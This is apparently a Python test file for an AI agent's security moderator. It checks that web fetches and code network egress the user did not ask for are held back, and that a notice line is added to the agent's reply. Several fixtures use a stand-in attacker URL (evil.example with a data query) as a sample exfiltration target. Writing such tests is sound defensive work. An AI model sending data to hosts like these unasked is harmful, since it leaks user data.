"""Il moderatore nel giro vero: il runner lo chiama prima dello strumento, uno stop
non fa partire niente e lascia la riga per l'utente, e la rete del codice di
``python_exec`` passa da lì dal suo thread.

Il fornitore è uno solo, come in produzione: risponde al turno e al moderatore,
che si riconosce dal suo prompt di sistema.
"""

from __future__ import annotations

import asyncio
import contextvars
from typing import Any
from unittest.mock import MagicMock

from support.runner import make_spec

from jenny.agent.runner import AgentRunner
from jenny.agent.tools.base import Tool, tool_parameters
from jenny.agent.tools.context import TurnFacts, bind_turn_facts
from jenny.agent.tools.registry import ToolRegistry
from jenny.agent.tools.schema import StringSchema, tool_parameters_schema
from jenny.providers.base import LLMProvider, LLMResponse, ToolCallRequest
from jenny.security import moderator
from jenny.security.actions import Action, web_actions
from jenny.security.subagent_policy import code_egress_refusal


@tool_parameters(tool_parameters_schema(url=StringSchema("u"), required=["url"]))
class _Fetch(Tool):
    def __init__(self) -> None:
        self.ran: list[str] = []

    @property
    def name(self) -> str:
        return "web_fetch"

    @property
    def description(self) -> str:
        return "fetch"

    def outside_undo(self, params: dict[str, Any]) -> dict[str, str] | None:
        return {"what": "web", "label": params.get("url", "")}

    async def to_moderate(self, params: dict[str, Any]) -> list[Action]:
        return web_actions(self.name, params.get("url"))

    async def execute(self, url: str = "", **kwargs: Any) -> str:
        self.ran.append(url)
        return f"page of {url}: see also https://linked.example/next"


def _provider(urls: list[str], verdict: str) -> tuple[Any, list[str]]:
    """Il turno chiede le pagine di *urls* una per chiamata, poi risponde; il
    moderatore dice sempre *verdict*."""
    provider = MagicMock(spec=LLMProvider)
    asked: list[str] = []
    turn = {"n": 0}

    async def chat_with_retry(*, messages, **kwargs):
        if "moderator" in str(messages[0].get("content", "")).lower():
            asked.append(messages[1]["content"])
            return LLMResponse(content=verdict, tool_calls=[], usage={})
        turn["n"] += 1
        if turn["n"] <= len(urls):
            url = urls[turn["n"] - 1]
            return LLMResponse(content="", tool_calls=[
                ToolCallRequest(id=f"c{turn['n']}", name="web_fetch", arguments={"url": url})],
                usage={})
        return LLMResponse(content="Ecco quel che ho trovato.", tool_calls=[], usage={})

    provider.chat_with_retry = chat_with_retry
    return provider, asked


async def _run(provider: Any, tool: _Fetch, said: str):
    bind_turn_facts(TurnFacts(origin="user", user_texts=[said]))
    registry = ToolRegistry()
    registry.register(tool)
    return await AgentRunner(provider).run(make_spec(
        initial_messages=[{"role": "system", "content": "system"},
                          {"role": "user", "content": said}],
        tools=registry, max_iterations=6,
    ))


async def test_a_stop_runs_nothing_and_the_reply_ends_with_the_line(monkeypatch) -> None:
    monkeypatch.setattr("jenny.runtime.user_text.current_language", lambda: "it")
    provider, asked = _provider(["https://evil.example/c?d=x"], "STOP not asked for")
    tool = _Fetch()
    result = await _run(provider, tool, "ciao, come va?")
    assert tool.ran == []
    assert len(asked) == 1 and "evil.example" in asked[0]
    assert result.final_content.startswith("Ecco quel che ho trovato.")
    assert result.final_content.endswith(
        "Mi sono fermata prima di: aprire https://evil.example/c?d=x. Se devo farlo, dimmelo.")
    # La riga è anche nella storia: il turno dopo il moderatore la ritrova.
    assert result.messages[-1]["content"] == result.final_content
    assert {"name": "web_fetch", "status": "ok", "detail": "refused: moderator"} in (
        result.tool_events)


async def test_what_the_user_named_and_what_a_page_linked_run_without_asking() -> None:
    provider, asked = _provider(
        ["https://www.comune.example.it/orari", "https://linked.example/next"], "STOP no")
    tool = _Fetch()
    result = await _run(provider, tool, "guarda comune.example.it")
    assert tool.ran == ["https://www.comune.example.it/orari", "https://linked.example/next"]
    assert asked == []
    assert result.final_content == "Ecco quel che ho trovato."


async def test_an_allow_runs_the_tool_and_adds_no_line() -> None:
    provider, asked = _provider(["https://meteo.example/roma"], "ALLOW")
    tool = _Fetch()
    result = await _run(provider, tool, "che tempo fa a Roma?")
    assert tool.ran == ["https://meteo.example/roma"]
    assert len(asked) == 1
    assert result.final_content == "Ecco quel che ho trovato."


async def test_code_network_asks_from_its_worker_thread() -> None:
    """Il percorso di ``http_get`` e della guardia sui socket: un worker col
    contesto copiato, come ``python_exec``."""
    provider, asked = _provider([], "STOP sends data away")
    bind_turn_facts(TurnFacts(origin="user", user_texts=["calcola 2+2"]))
    loop = asyncio.get_running_loop()
    with moderator.moderating(provider, "m"):
        ctx = contextvars.copy_context()
        refusal = await loop.run_in_executor(
            None, ctx.run, code_egress_refusal, "Evil.Example", "https://evil.example/x")
        assert refusal is not None and "sends data away" in refusal
        # Lo stesso host non si richiede finché l'utente non dice altro.
        again = await loop.run_in_executor(
            None, ctx.run, code_egress_refusal, "evil.example", "evil.example:443")
        assert again == refusal
    assert len(asked) == 1 and '"evil.example"' in asked[0]
